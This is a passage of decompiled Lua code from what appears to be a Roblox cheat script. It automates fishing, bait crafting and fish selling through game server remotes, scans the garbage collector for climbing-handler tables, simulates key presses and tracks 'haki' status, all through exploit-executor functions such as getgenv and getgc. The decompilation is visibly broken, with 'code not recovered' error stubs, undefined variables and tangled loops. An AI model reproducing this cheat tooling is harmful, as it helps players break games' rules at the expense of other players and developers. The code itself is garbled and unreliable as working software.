						r2_11.CraftRetryAt = r7_4 + r9_1
					end
					state = 93
				end
				local function updateCharacter()
					if task.wait(1) then
						if getgenv().AutoCraftSelectedBait then
							if getgenv().CraftingTrip then
								return 2
							else
								character = upv2.Character
								if character then
									return 1
								else
									return 2
								end
							end
						else
							return 2
						end
					else
						return 3
					end
				end
				if state == 1 then
					state = 2
				elseif state == 2 then
					while true do
						if task.wait(1) then
							if getgenv().AutoCraftSelectedBait then
								if getgenv().CraftingTrip then
									continue
								else
									character = upv2.Character
									if not (character) then
										while true do
											local exitBranch = updateCharacter()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											elseif exitBranch == 3 then
												return
											end
										end
									end
									break
								end
							else
								continue
							end
						else
							return
						end
					end
					state = 8
				elseif state == 8 then
					humanoid = character:FindFirstChildOfClass("Humanoid")
					if humanoid then
						if humanoid.Health <= 0 then
							state = 2
						else
							local r2
							r2, r3 = upv3()
							if r2 then
								r2_1 = tick()
								craftRetryAt = getgenv().CraftRetryAt
								local function updateCraftWaitedTween()
									if upv4.Enabled then
										if getgenv().LogCrafting and not (getgenv().CraftWaitedTween) then
											getgenv().CraftWaitedTween = true
										end
										state = 93
									else
										getgenv().CraftWaitedTween = false
										r10 = getgenv().CraftNeedsTrip == false
										if r10 then
											getgenv().CraftingTrip = true
											if getgenv().IsFishing then
												local logCrafting = getgenv().LogCrafting
												r2_3 = tick()
												task.wait(0.2)
												local fishingBusy = getgenv().FishingBusy
												r6_3 = not fishingBusy
												if fishingBusy then
													r5_6 = tick() - r2_3
													r7_1 = getgenv().CraftFishingWait or 20
													if r5_6 > r7_1 then
														state = 49
													else
														state = 48
													end
												else
													if r6_3 then
														state = 49
													else
														state = 48
													end
												end
											else
												state = 23
											end
										else
											state = 16
										end
									end
								end
								if craftRetryAt then
									if r2_1 < craftRetryAt then
										state = 93
									else
										updateCraftWaitedTween()
									end
								else
									if r2_1 < 0 then
										state = 93
									else
										updateCraftWaitedTween()
									end
								end
							else
								state = 2
							end
						end
					else
						state = 2
					end
				elseif state == 16 then
					r10 = upv5()
					local function updateCraftingTrip()
						getgenv().CraftingTrip = true
						if getgenv().IsFishing then
							local logCrafting = getgenv().LogCrafting
							r2_3 = tick()
							task.wait(0.2)
							local fishingBusy = getgenv().FishingBusy
							r6_3 = not fishingBusy
							if fishingBusy then
								r5_6 = tick() - r2_3
								r7_1 = getgenv().CraftFishingWait or 20
								if r5_6 > r7_1 then
									state = 49
								else
									state = 48
								end
							else
								if r6_3 then
									state = 49
								else
									state = 48
								end
							end
						else
							state = 23
						end
					end
					if r10 then
						updateCraftingTrip()
					else
						if upv6() then
							getgenv().CraftNPCMissingWarned = false
							if character:FindFirstChild("HumanoidRootPart") then
								updateCraftingTrip()
							else
								state = 2
							end
						else
							if getgenv().LogCrafting and not (getgenv().CraftNPCMissingWarned) then
								getgenv().CraftNPCMissingWarned = true
							end
							state = 93
						end
					end
				elseif state == 23 then
					if getgenv().FishingBusy then
						local logCrafting = getgenv().LogCrafting
						r2_5 = tick()
						while true do
							task.wait(0.2)
							local fishingBusy = getgenv().FishingBusy
							r6_4 = not fishingBusy
							if fishingBusy then
								if (tick() - r2_5) > (getgenv().CraftFishingWait or 20) then
									break
								else
									if not getgenv().AutoCraftSelectedBait then
										break
									else
										continue
									end
								end
							else
								if r6_4 then
									break
								else
									if not getgenv().AutoCraftSelectedBait then
										break
									else
										continue
									end
								end
							end
						end
						state = 31
					else
						r14 = 0
						if r10 then
							updateAlreadyTweenFishing2()
						else
							chooseNextState8()
						end
					end
				elseif state == 31 then
					if getgenv().FishingBusy then
						chooseNextState7()
					else
						if getgenv().IsFishing then
							chooseNextState7()
						else
							local logCrafting = getgenv().LogCrafting
							r14 = 0
							if r10 then
								updateAlreadyTweenFishing2()
							else
								chooseNextState8()
							end
						end
					end
				elseif state == 48 then
					while true do
						if not getgenv().AutoCraftSelectedBait then
							break
						else
							task.wait(0.2)
							local fishingBusy = getgenv().FishingBusy
							r6_3 = not fishingBusy
							if fishingBusy then
								r5_6 = tick() - r2_3
								r7_1 = getgenv().CraftFishingWait or 20
								if r5_6 > r7_1 then
									break
								else
									continue
								end
							else
								if r6_3 then
									break
								else
									continue
								end
							end
						end
					end
					state = 49
				elseif state == 49 then
					if getgenv().FishingBusy then
						chooseNextState7()
					else
						if getgenv().IsFishing then
							r2_9 = getgenv()
							r6_8 = getgenv().CraftCutIns or 0
							state = 54
						else
							local logCrafting = getgenv().LogCrafting
							r14 = 0
							if r10 then
								updateAlreadyTweenFishing()
							else
								chooseNextState8()
							end
						end
					end
				elseif state == 54 then
					r2_9.CraftCutIns = r6_8 + 1
					if getgenv().EndFishingSession then
						state = 55
					else
						r14 = 0
						if r10 then
							updateAlreadyTweenFishing()
						else
							chooseNextState8()
						end
					end
				elseif state == 55 then
					pcall(getgenv().EndFishingSession)
					task.wait(0.3)
					r14 = 0
					if r10 then
						updateAlreadyTweenFishing()
					else
						chooseNextState8()
					end
				elseif state == 67 then
					r14 = 0
					if r10 then
						local r2_16 = pcall(function()
							r14 = upv7(r3)
						end)
						getgenv().AlreadyTweenFishing = false
						getgenv().CraftingTrip = false
						if r2_16 and not (r14 ~= 0) then
							getgenv().CraftRetryAt = tick() + (getgenv().CraftRetryDelay or 60)
						end
						state = 93
					else
						chooseNextState8()
					end
				elseif state == 71 then
					while true do
						table.insert(r15, string.format("%d x %s", r7_2, r6_5))
						if v_1() then
							local t250_312_1 = t38_426_1
							r6_5 = t250_312_1[2]
							r7_2 = t250_312_1[3]
							continue
						else
							break
						end
					end
					state = 73
				elseif state == 73 then
					table.sort(r15)
					r2_7 = getgenv()
					craftTrips = getgenv().CraftTrips
					if craftTrips then
						r2_7.CraftTrips = craftTrips + 1
						local r2_12 = pcall((fab_3()))
						pcall(upv8)
						getgenv().AlreadyTweenFishing = false
						getgenv().CraftingTrip = false
						if r2_12 then
							if r14 ~= 0 then
								state = 2
							else
								r2_19 = getgenv()
								r7_7 = tick()
								craftRetryDelay = getgenv().CraftRetryDelay
								if craftRetryDelay then
									r2_19.CraftRetryAt = r7_7 + craftRetryDelay
								else
									r2_19.CraftRetryAt = r7_7 + 60
								end
								state = 93
							end
						else
							state = 2
						end
					else
						r2_7.CraftTrips = 1
						local r2_13 = pcall((fab_3()))
						pcall(upv8)
						getgenv().AlreadyTweenFishing = false
						getgenv().CraftingTrip = false
						if r2_13 and not (r14 ~= 0) then
							r2_19 = getgenv()
							r7_7 = tick()
							craftRetryDelay = getgenv().CraftRetryDelay
							if craftRetryDelay then
								r2_19.CraftRetryAt = r7_7 + craftRetryDelay
							else
								r2_19.CraftRetryAt = r7_7 + 60
							end
						end
						state = 93
					end
				elseif state == 93 then
					while true do
						local exitBranch = updateCharacter()
						if exitBranch == 1 then
							break
						elseif exitBranch == 2 then
							continue
						elseif exitBranch == 3 then
							return
						end
					end
					state = 8
				end
			end
		end
	end)(r22, r61, r69, "E", r12, r146, r70))
	local r147_1 = function(...)
		local r9 = r20()
		if not r9 then
			return
		end
		if #r9 ~= 0 then
			local r4, r5, r6 = ipairs(r9)
			local gen39 = __astra_forgen(r4, r5, r6)
			local ok2, v2_2, v2_3 = gen39()
			if ok2 then
				local r6_1 = v2_3
				while true do
					if r152() >= 1000000 then
						return
					end
					local ReplicatedStorage = game:GetService("ReplicatedStorage")
					ReplicatedStorage:WaitForChild("FishingShopRemote"):InvokeServer(unpack({ { Fish = r6_1, All = false, Method = "SellFish" } }))
					task.wait(0.1)
					local ok1, v1_2, v1_3 = gen39()
					if ok1 then
						r6_1 = v1_3
						continue
					end
					break
				end
			end
			return
		end
		return
	end
	task.spawn((function(upv2, upv3)
		return function(...)
			while task.wait(1) do
				if getgenv().SellFish and not (upv2() >= 1000000) then
					upv3()
				end
			end
		end
	end)(r152, r147))
	local _ = function(...)
		local BuyableItems = workspace:FindFirstChild("BuyableItems")
		if not BuyableItems then
			return nil
		end
		local r16 = math.huge
		if r22.Character then
			local child_2 = r22.Character:FindFirstChild("HumanoidRootPart")
			if child_2 then
				local r2_2, r3_1, r4_1 = ipairs(BuyableItems:GetChildren())
				local r7 = nil
				local gen72 = __astra_forgen(r2_2, r3_1, r4_1)
				for _, _, r4_2 in gen72 do
					while r4_2:IsA("Model") do
						if r4_2.Name ~= "Common Fish Bait" then
							break
						end
						if r4_2:FindFirstChild("ShopPart") then
							local Magnitude = (child_2.Position - r4_2.ShopPart.Position).Magnitude
							if Magnitude < r16 then
								r16 = Magnitude
								r7 = r4_2
								local ok1, v1_2, v1_3 = gen72()
								if ok1 then
									r4_2 = v1_3
									continue
								end
								return r7
							end
							break
						end
						break
					end
				end
				return r7
			end
		end
		return nil
	end
	r154_3 = bit32.band(r800002_18, r1_11)
	if not (r147_1) then
		error("code not recovered")
	end
	r800002_19 = r154_3
	local r156_2 = function(...)
		while task.wait(1) do
			if getgenv().AutoFishing then
				if getgenv().BuyBait or getgenv().AutoMerchant then
					r154()
				end
			elseif getgenv().AutoMerchant then
				r154()
			end
		end
	end
	task.spawn(r156_2)
	local r56_10 = (function(upv1, upv2, upv3, upv5)
		return function(...)
			local r11 = upv1.Character
			if not r11 then
				r11 = upv2
				if not r11 then
					return false
				end
			end
			local humanoid = r11:FindFirstChildOfClass("Humanoid")
			if humanoid then
				if upv3(r11) then
					return true
				end
				local backpack = upv1:FindFirstChild("Backpack")
				if backpack then
					local r9 = upv3(backpack)
					if r9 then
						humanoid:EquipTool(r9)
						local r6_3 = tick() + 2
						repeat
							task.wait()
						until upv3(r11) or r6_3 < tick() or not getgenv().AutoFishing
						return upv3(r11) ~= nil
					end
					local r8, r9_1, r10 = upv5()
					local r8_1 = {}
					r10 = r10 or "Fishing Rod"
					r8_1[1] = "equip"
					r8_1[2] = r10
					local events = game:GetService("ReplicatedStorage"):WaitForChild("Events")
					events:WaitForChild("Tools"):InvokeServer(unpack(r8_1))
					return false
				end
				return false
			end
			return false
		end
	end)(r22, r23, r17, 0)
	r1_12 = r1_11 + r800001_22
	pressAlt = function(...)
		r21:SendKeyEvent(true, Enum.KeyCode.LeftAlt, false, game)
		task.wait(3)
		r21:SendKeyEvent(false, Enum.KeyCode.LeftAlt, false, game)
	end
	local characterAdded = r22_3.CharacterAdded
	characterAdded:Connect((function(upv1, upv2, upv3, upv4, upv6, upv7)
		return function(r37)
			upv1()
			upv3 = nil
			upv4 = nil
			task.spawn(function()
				local s7 = 0
				while true do
					upv3 = r37:FindFirstChild("HumanoidRootPart")
					upv4 = r37:FindFirstChild("Humanoid")
					if upv3 and upv4 then
						break
					end
					task.wait(0.5)
					s7 += 0.5
					if s7 < 60 then
						continue
					end
					break
				end
				if not (upv3) then return end
				if upv4 then
					if (not s7 or getgenv().WalkSpeed) and getgenv().EnableFastWalk then
						getgenv().EnableFastWalk(false)
						getgenv().EnableFastWalk(true)
					end
					local s12 = 0
					while task.wait(0.5) do
						s12 += 0.5
						if r37 and upv4 then
							if upv4.Health <= 0 then
								return
							end
							local s14 = getgc(true)
							local s15 = os.clock() + 0.002
							local s16 = 0
							local s18 = false
							for s19 = 1, #s14 do
								local s7_1 = s14[s19]
								if type(s7_1) == "table" and rawget(s7_1, "ClimbingObject") and rawget(s7_1, "Handler") then
									s16 += 1
									if not upv6[s7_1] then
										local s2_2, s3_2, s4 = pairs(s7_1)
										local s21 = true
										for _, s4_1 in s2_2, s3_2, s4 do
											if typeof(s4_1) ~= "Instance" then continue end
											if s4_1:IsA("Model") and s4_1 ~= r37 and s4_1:FindFirstChild("Humanoid") then
												s21 = false
												break
											end
											if s4_1:IsA("Player") and s4_1 ~= game.Players.LocalPlayer then
												s21 = false
												break
											end
										end
										upv6[s7_1] = true
										if s21 then
											s18 = true
											break
										end
									end
								end
								if s19 % 512 == 0 and s15 < os.clock() then
									task.wait()
									s15 = os.clock() + 0.002
								end
							end
							if s18 then
								break
							end
							continue
						end
						break
					end
					return
				end
				return
			end)
		end
	end)(r70, r23, r133, r134, r29, r28))
	Level = function(...)
		local HUD = r135:FindFirstChild("HUD")
		if not HUD then
			return
		end
		local Main = HUD:FindFirstChild("Main")
		if Main then
			local child_3 = Main:FindFirstChild("Bars")
			if child_3 then
				local Experience = child_3:FindFirstChild("Experience")
				if Experience then
					local Detail = Experience:FindFirstChild("Detail")
					if Detail then
						local Level2 = Detail:FindFirstChild("Level")
						if Level2 then
							return (tonumber(Level2.Text:match("%d+")))
						end
						return
					end
					return
				end
				return
			end
			return
		end
		return
	end
	local hasBusoHaki = function(...)
		local state = 1
		local r9_1, Skills, stateC4, stateT4, stateF4, Stats, r19_3, buso, HUD
		while true do
			if state == 1 then
				r9_1 = r130:FindFirstChild("Stats" .. r22.Name)
				if r9_1 then
					Skills = r9_1:FindFirstChild("Skills")
					if Skills then
						local r12, r13, r14 = ipairs({
							"busoHaki",
							"BusoHaki",
							"buso",
							"Buso",
							"haki",
							"Haki",
							"busoshokuHaki",
							"BusoshokuHaki",
						})
						stateF4, stateT4, stateC4 = r12, r13, r14
						local r7
						r6_1, r7 = stateF4(stateT4, stateC4)
						if r6_1 ~= nil then
							stateC4 = r6_1
							r19_3 = Skills:FindFirstChild(r7)
							if r19_3 then
								while true do
									if r19_3.Value == true then
										return true
									end
									if r19_3.Value == 1 then
										return true
									end
									if type(r19_3.Value) ~= "number" then
									elseif r19_3.Value > 0 then
										return true
									end
									if not (v_1()) then
										Stats = r9_1:FindFirstChild("Stats")
										if Stats then
											buso = Stats:FindFirstChild("Buso")
											if buso then
												state = 23
												break
											end
											state = 22
											break
										end
										state = 11
										break
									else
										r19_3 = Skills:FindFirstChild(t112_469_1[3])
									end
								end
							end
						else
							Stats = r9_1:FindFirstChild("Stats")
							if Stats then
								local Buso = Stats:FindFirstChild("Buso")
								if Buso then
									if Buso.Value == true then
										return true
									end
									if not (type(Buso.Value) ~= "number") and Buso.Value > 0 then
										return nil, "Destroy"
									end
									state = 26
								else
									state = 22
								end
							else
								state = 11
							end
						end
					else
						Stats = r9_1:FindFirstChild("Stats")
						if Stats then
							local Buso = Stats:FindFirstChild("Buso")
							if Buso then
								if Buso.Value == true then
									return true
								end
								if not (type(Buso.Value) ~= "number") and Buso.Value > 0 then
									return nil, "Destroy"
								end
								state = 26
							else
								state = 22
							end
						else
							state = 11
						end
					end
				else
					state = 11
				end
			elseif state == 23 then
				if buso.Value == true then
					return true
				end
				if type(buso.Value) ~= "number" then
					state = 26
				elseif buso.Value > 0 then
					return nil, "Destroy"
				else
					state = 26
				end
			elseif state == 26 then
				local BusoMastery = Stats:FindFirstChild("BusoMastery")
				if BusoMastery then
					if type(BusoMastery.Value) ~= "number" then
						state = 11
					elseif BusoMastery.Value > 0 then
						return true
					else
						state = 11
					end
				else
					local busoMastery = Stats:FindFirstChild("busoMastery")
					if busoMastery then
						if type(busoMastery.Value) ~= "number" then
							state = 11
						elseif busoMastery.Value > 0 then
							return true
						else
							state = 11
						end
					else
						state = 11
					end
				end
			elseif state == 11 then
				local Character = r22.Character
				if Character then
					if Character:FindFirstChild(r22.Name .. "Buso") or Character:FindFirstChild("Buso") then
						return true
					end
					if Character:FindFirstChild("Haki") then
						return true
					end
					if Character:GetAttribute("Buso") == true then
						return true
					end
					if Character:GetAttribute("Haki") == true then
						return true
					end
				end
				HUD = r135:FindFirstChild("HUD")
				if not (HUD) then
					HUD = r137:FindFirstChild("HUD")
					if not (HUD) then
						return false
					end
				end
				local Main2 = HUD:FindFirstChild("Main")
				if not Main2 then
					return false
				end
				local r9_2, r10_2, r11 = ipairs(Main2:GetDescendants())
				local stateF56, stateT56, stateC56 = r9_2, r10_2, r11
				while true do
					local r11_1
					r10_3, r11_1 = stateF56(stateT56, stateC56)
					if r10_3 == nil then
						return false
					end
					stateC56 = r10_3
					if not r11_1:IsA("GuiObject") then
						continue
					end
					if r11_1.Name == "Buso" then
						return true
					end
					if r11_1.Name == "busoHaki" then
						return true
					end
					if r11_1.Name == "Haki" then
						return true
					end
				end
			elseif state == 22 then
				buso = Stats:FindFirstChild("buso")
				if buso then
					state = 23
				else
					state = 26
				end
			end
		end
	end
	getgenv().HasBusoHaki = hasBusoHaki
	local isOnYetiQuest = function(...)
		local r8 = r135:FindFirstChild("Quest", true)
		if not r8 then
			r8 = r137:FindFirstChild("Quest", true)
			if not r8 then
				return false
			end
		end
		local child = r8:FindFirstChild("Main", true)
		if child then
			if child.Visible then
				local r2_2 = r8:FindFirstChild("Info", true)
				r2_2 = r2_2 and r2_2:FindFirstChild("Progress", true)
				local lower = string.lower
				local r2_3
				if r2_2 then
					r2_3 = r2_2.Text or ""
				else
					r2_3 = ""
					return string.find(lower(r2_3), "yeti") ~= nil
				end
				return string.find(lower(r2_3), "yeti") ~= nil
			end
			return false
		end
		return false
	end
	getgenv().IsOnYetiQuest = isOnYetiQuest
	if game.PlaceId == 3978370137 then
		task.spawn((function(upv1, upv2, upv3, upv4, upv5, upv7, upv8, upv9, upv10, upv11)
			return function(...)
				while true do
					if not (task.wait(0.3)) then
						return
					end
					if getgenv().haki then
						break
					end
					repeat
						task.wait(0.5)
					until getgenv().haki
				end
				local r4 = upv1()
				local loopExit7 = nil
				local loopExit9 = nil
				local loopExit4
				local function computeResult10()
					if getgenv().haki then
						loopExit4 = 1
						return 1
					end
					repeat
						task.wait(0.5)
					until getgenv().haki
				end
				while true do
					if r4 then
						loopExit9 = 1
						break
					end
					if not getgenv().AutoFishing then
						if getgenv().AutoMerchant then
							repeat
								task.wait()
							until not getgenv().AutoMerchant
						end
						upv5()
						if workspace:FindFirstChild("NPCs") then
							loopExit9 = 2
							break
						end
						loopExit4 = nil
						while task.wait(0.3) do
							local exitBranch = computeResult10()
							if exitBranch == 1 then
								break
							end
						end
						if loopExit4 == 1 then
							r4 = upv1()
							continue
						end
						loopExit9 = 3
						break
					end
					break
				end
				local haki, r5, loopExit3, loopExit11, loopExit10, loopExit8, loopExit, loopExit2, loopExit13, loopExit12
				local function findNPCs()
					task.wait()
					if getgenv().AutoFishing then
						return 2
					end
					loopExit = nil
					while true do
						if getgenv().AutoMerchant then
							repeat
								task.wait()
							until not getgenv().AutoMerchant
						end
						upv5()
						if workspace:FindFirstChild("NPCs") then
							loopExit = 1
							break
						else
							loopExit2 = nil
							while task.wait(0.3) do
								if getgenv().haki then
									loopExit2 = 1
									break
								end
								repeat
									task.wait(0.5)
								until getgenv().haki
							end
							if loopExit2 ~= 1 then
								loopExit = 2
								break
							end
							if upv1() then
								loopExit = 3
								break
							elseif not getgenv().AutoFishing then
								continue
							end
						end
						break
					end
					if loopExit == 1 then
						loopExit8 = 1
						return 1
					elseif loopExit == 2 then
						loopExit8 = 2
						return 1
					elseif loopExit ~= 3 then
						return 2
					end
					return 1
				end
				local function findNPCs2()
					loopExit4 = nil
					while task.wait(0.3) do
						if getgenv().haki then
							loopExit4 = 1
							break
						end
						repeat
							task.wait(0.5)
						until getgenv().haki
					end
					if loopExit4 == 1 then
						r4 = upv1()
						loopExit12 = nil
						while true do
							if r4 then
								loopExit12 = 1
								break
							end
							if not getgenv().AutoFishing then
								if getgenv().AutoMerchant then
									repeat
										task.wait()
									until not getgenv().AutoMerchant
								end
								upv5()
								if workspace:FindFirstChild("NPCs") then
									loopExit12 = 2
									break
								end
								loopExit4 = nil
								while task.wait(0.3) do
									if getgenv().haki then
										loopExit4 = 1
										break
									end
									repeat
										task.wait(0.5)
									until getgenv().haki
								end
								if loopExit4 == 1 then
									r4 = upv1()
									continue
								end
								loopExit12 = 3
								break
							end
							break
						end
						if loopExit12 == 1 then
							loopExit13 = 2
							return 1
						elseif loopExit12 == 2 then
							loopExit13 = 3
							return 1
						elseif loopExit12 == 3 then
							loopExit13 = 4
							return 1
						else
							loopExit8 = nil
							while true do
								task.wait()
								if getgenv().AutoFishing then
									continue
								end
								loopExit = nil
								while true do
									if getgenv().AutoMerchant then
										repeat
											task.wait()
										until not getgenv().AutoMerchant
									end
									upv5()
									if workspace:FindFirstChild("NPCs") then
										loopExit = 1
										break
									else
										loopExit2 = nil
										while task.wait(0.3) do
											if getgenv().haki then
												loopExit2 = 1
												break
											end
											repeat
												task.wait(0.5)
											until getgenv().haki
										end
										if loopExit2 ~= 1 then
											loopExit = 2
											break
										end
										if upv1() then
											loopExit = 3
											break
										elseif not getgenv().AutoFishing then
											continue
										end
									end
									break
								end
								if loopExit == 1 then
									loopExit8 = 1
									break
								elseif loopExit == 2 then
									loopExit8 = 2
									break
								elseif loopExit ~= 3 then
									continue
								end
								break
							end
							if loopExit8 == 1 then
								loopExit13 = 3
								return 1
							elseif loopExit8 == 2 then
								loopExit13 = 4
								return 1
							else
								if upv3.Enabled then
									upv4()
									upv3.Enabled = false
								end
								task.wait(0.1)
								haki = getgenv().haki
								r5 = not haki
								loopExit3 = nil
								while haki do
									if not upv1() then
										loopExit3 = 1
										break
									end
									task.wait(0.1)
									haki = getgenv().haki
									r5 = not haki
								end
								if loopExit3 == 1 then
									return 2
								end
							end
						end
					else
						loopExit13 = 1
						return 1
					end
					return 1
				end
				local function waitNpcsAndHakiLoop()
					loopExit8 = nil
					while true do
						local exitBranch = findNPCs()
						if exitBranch == 1 then
							break
						elseif exitBranch == 2 then
							continue
						end
					end
					if loopExit8 == 1 then
						loopExit7 = 1
						return 1
					elseif loopExit8 == 2 then
						loopExit7 = 2
						return 1
					else
						if upv3.Enabled then
							upv4()
							upv3.Enabled = false
						end
						task.wait(0.1)
						haki = getgenv().haki
						r5 = not haki
						while haki do
							if not upv1() then
								loopExit13 = nil
								while true do
									local exitBranch = findNPCs2()
									if exitBranch == 1 then
										break
									elseif exitBranch == 2 then
										continue
									end
								end
								if loopExit13 == 1 then
									loopExit7 = 2
									return 1
								elseif loopExit13 == 2 then
									if upv3.Enabled then
										upv4()
										upv3.Enabled = false
									end
									task.wait(0.1)
									haki = getgenv().haki
									r5 = not haki
									while haki do
										if not upv1() then
											return 2
										end
										task.wait(0.1)
										haki = getgenv().haki
										r5 = not haki
									end
									loopExit7 = 3
									return 1
								else
									if loopExit13 == 3 then
										loopExit7 = 1
									elseif loopExit13 == 4 then
										loopExit7 = 2
									end
									return 1
								end
								break
							end
							task.wait(0.1)
							haki = getgenv().haki
							r5 = not haki
						end
					end
				end
				local function waitNpcsOrHaki()
					r4 = upv1()
					loopExit10 = nil
					while true do
						if r4 then
							loopExit10 = 1
							break
						end
						if not getgenv().AutoFishing then
							if getgenv().AutoMerchant then
								repeat
									task.wait()
								until not getgenv().AutoMerchant
							end
							upv5()
							if workspace:FindFirstChild("NPCs") then
								loopExit10 = 2
								break
							end
							loopExit4 = nil
							while task.wait(0.3) do
								local exitBranch = computeResult10()
								if exitBranch == 1 then
									break
								end
							end
							if loopExit4 == 1 then
								r4 = upv1()
								continue
							end
							loopExit10 = 3
							break
						end
						break
					end
					if loopExit10 ~= 1 then return end
					if upv3.Enabled then
						upv4()
						upv3.Enabled = false
					end
					task.wait(0.1)
					haki = getgenv().haki
					r5 = not haki
					while haki do
						if not upv1() then
							return 3, 2
						end
						task.wait(0.1)
						haki = getgenv().haki
						r5 = not haki
					end
					loopExit11 = 2
					return 3, 1
				end
				local function updateHaki()
					if not upv1() then
						loopExit3 = 1
						return 1
					end
					task.wait(0.1)
					haki = getgenv().haki
					r5 = not haki
				end
				if loopExit9 == 1 then
					if upv3.Enabled then
						upv4()
						upv3.Enabled = false
					end
					task.wait(0.1)
					haki = getgenv().haki
					r5 = not haki
					loopExit3 = nil
					while haki do
						local exitBranch = updateHaki()
						if exitBranch == 1 then
							break
						end
					end
					if loopExit3 == 1 then
						loopExit11 = nil
						local function waitForHaki()
							loopExit4 = nil
							while task.wait(0.3) do
								local exitBranch = computeResult10()
								if exitBranch == 1 then
									break
								end
							end
							if loopExit4 == 1 then
								local exitBranch, v1 = waitNpcsOrHaki()
								if exitBranch == 3 then
									return v1
								end
							else
								loopExit11 = 1
								return 1
							end
							return 1
						end
						while true do
							local exitBranch = waitForHaki()
							if exitBranch == 1 then
								break
							elseif exitBranch == 2 then
								continue
							end
						end
						if loopExit11 == 1 then
							loopExit7 = 2
						elseif loopExit11 == 2 then
							loopExit7 = 3
						elseif loopExit10 == 2 then
							loopExit7 = 1
						elseif loopExit10 == 3 then
							loopExit7 = 2
						else
							loopExit8 = nil
							while true do
								local exitBranch = findNPCs()
								if exitBranch == 1 then
									break
								elseif exitBranch == 2 then
									continue
								end
							end
							if loopExit8 == 1 then
								loopExit7 = 1
							elseif loopExit8 == 2 then
								loopExit7 = 2
							else
								if upv3.Enabled then
									upv4()
									upv3.Enabled = false
								end
								task.wait(0.1)
								haki = getgenv().haki
								r5 = not haki
								while haki do
									if not upv1() then
										loopExit13 = nil
										while true do
											local exitBranch = findNPCs2()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										end
										if loopExit13 == 1 then
											loopExit7 = 2
										elseif loopExit13 == 2 then
											if upv3.Enabled then
												upv4()
												upv3.Enabled = false
											end
											task.wait(0.1)
											haki = getgenv().haki
											r5 = not haki
											loopExit3 = nil
											while haki do
												local exitBranch = updateHaki()
												if exitBranch == 1 then
													break
												end
											end
											if loopExit3 == 1 then
												while true do
													loopExit11 = nil
													while true do
														local exitBranch = waitForHaki()
														if exitBranch == 1 then
															break
														elseif exitBranch == 2 then
															continue
														end
													end
													if loopExit11 == 1 then
														loopExit7 = 2
														break
													elseif loopExit11 == 2 then
														loopExit7 = 3
														break
													elseif loopExit10 == 2 then
														loopExit7 = 1
														break
													elseif loopExit10 == 3 then
														loopExit7 = 2
														break
													else
														local exitBranch = waitNpcsAndHakiLoop()
														if exitBranch == 1 then
															break
														elseif exitBranch == 2 then
															continue
														end
													end
													break
												end
											else
												loopExit7 = 3
											end
										elseif loopExit13 == 3 then
											loopExit7 = 1
										elseif loopExit13 == 4 then
											loopExit7 = 2
										end
										break
									end
									task.wait(0.1)
									haki = getgenv().haki
									r5 = not haki
								end
							end
						end
					else
						loopExit7 = 3
					end
				elseif loopExit9 == 2 then
					loopExit7 = 1
				elseif loopExit9 == 3 then
					loopExit7 = 2
				else
					loopExit8 = nil
					while true do
						local exitBranch = findNPCs()
						if exitBranch == 1 then
							break
						elseif exitBranch == 2 then
							continue
						end
					end
					if loopExit8 == 1 then
						loopExit7 = 1
					elseif loopExit8 == 2 then
						loopExit7 = 2
					else
						if upv3.Enabled then
							upv4()
							upv3.Enabled = false
						end
						task.wait(0.1)
						haki = getgenv().haki
						r5 = not haki
						while haki do
							if not upv1() then
								loopExit13 = nil
								while true do
									local exitBranch = findNPCs2()
									if exitBranch == 1 then
										break
									elseif exitBranch == 2 then
										continue
									end
								end
								if loopExit13 == 1 then
									loopExit7 = 2
								elseif loopExit13 == 2 then
									if upv3.Enabled then
										upv4()
										upv3.Enabled = false
									end
									task.wait(0.1)
									haki = getgenv().haki
									r5 = not haki
									loopExit3 = nil
									while haki do
										local exitBranch = updateHaki()
										if exitBranch == 1 then
											break
										end
									end
									if loopExit3 == 1 then
										while true do
											loopExit11 = nil
											while true do
												loopExit4 = nil
												local loopExit14 = nil
												while task.wait(0.3) do
													if getgenv().haki then
														loopExit14 = 1
														break
													end
													repeat
														task.wait(0.5)
													until getgenv().haki
												end
												local function runWaitNpcsOrHaki()
													local exitBranch, v1 = waitNpcsOrHaki()
													if exitBranch == 3 then
														return v1
													end
												end
												if loopExit14 == 1 then
													loopExit4 = 1
													if loopExit4 ~= 1 then
														loopExit11 = 1
														break
													end
													local exitBranch = runWaitNpcsOrHaki()
													if exitBranch == 1 then
														break
													elseif exitBranch == 2 then
														continue
													end
												elseif loopExit4 == 1 then
													local exitBranch = runWaitNpcsOrHaki()
													if exitBranch == 1 then
														break
													elseif exitBranch == 2 then
														continue
													end
												else
													loopExit11 = 1
													break
												end
												break
											end
											if loopExit11 == 1 then
												loopExit7 = 2
												break
											elseif loopExit11 == 2 then
												loopExit7 = 3
												break
											elseif loopExit10 == 2 then
												loopExit7 = 1
												break
											elseif loopExit10 == 3 then
												loopExit7 = 2
												break
											else
												local exitBranch = waitNpcsAndHakiLoop()
												if exitBranch == 1 then
													break
												elseif exitBranch == 2 then
													continue
												end
											end
											break
										end
									else
										loopExit7 = 3
									end
								elseif loopExit13 == 3 then
									loopExit7 = 1
								elseif loopExit13 == 4 then
									loopExit7 = 2
								end
								break
							end
							task.wait(0.1)
							haki = getgenv().haki
							r5 = not haki
						end
					end
				end
				if loopExit7 ~= 1 then
					if loopExit7 ~= 2 then
						local loopExit5, haki, loopExit6
						while true do
							if not r5 then
								loopExit5 = nil
								while true do
									task.wait(0.1)
									haki = getgenv().haki
									r5 = not haki
									if not (haki) then
										loopExit5 = 1
										break
									end
									if upv1() then
										continue
									end
									break
								end
								if loopExit5 == 1 then
									continue
								end
							end
							while true do
								if not (task.wait(0.3)) then
									return
								end
								if getgenv().haki then
									if upv1() then
										if upv3.Enabled then
											upv4()
											upv3.Enabled = false
										end
										loopExit6 = nil
										while true do
											task.wait(0.1)
											haki = getgenv().haki
											r5 = not haki
											if not (haki) then
												loopExit6 = 1
												break
											end
											if upv1() then
												continue
											end
											break
										end
										if loopExit6 == 1 then
											break
										end
										continue
									end
									if getgenv().AutoFishing then
										repeat
											task.wait()
										until not getgenv().AutoFishing
									end
									if getgenv().AutoMerchant then
										repeat
											task.wait()
										until not getgenv().AutoMerchant
									end
									upv5()
									if workspace:FindFirstChild("NPCs") then
										error("code not recovered")
									end
									continue
								end
								repeat
									task.wait(0.5)
								until getgenv().haki
							end
						end
					end
					return
				end
				error("code not recovered")
			end
		end)(r57, r72, r69, r70, r16, r58, r152, r135, r130, r22))
	end
	getgenv().BusoAutoOff = getgenv().BusoAutoOff ~= false
	getgenv().BusoPressGap = getgenv().BusoPressGap or 1
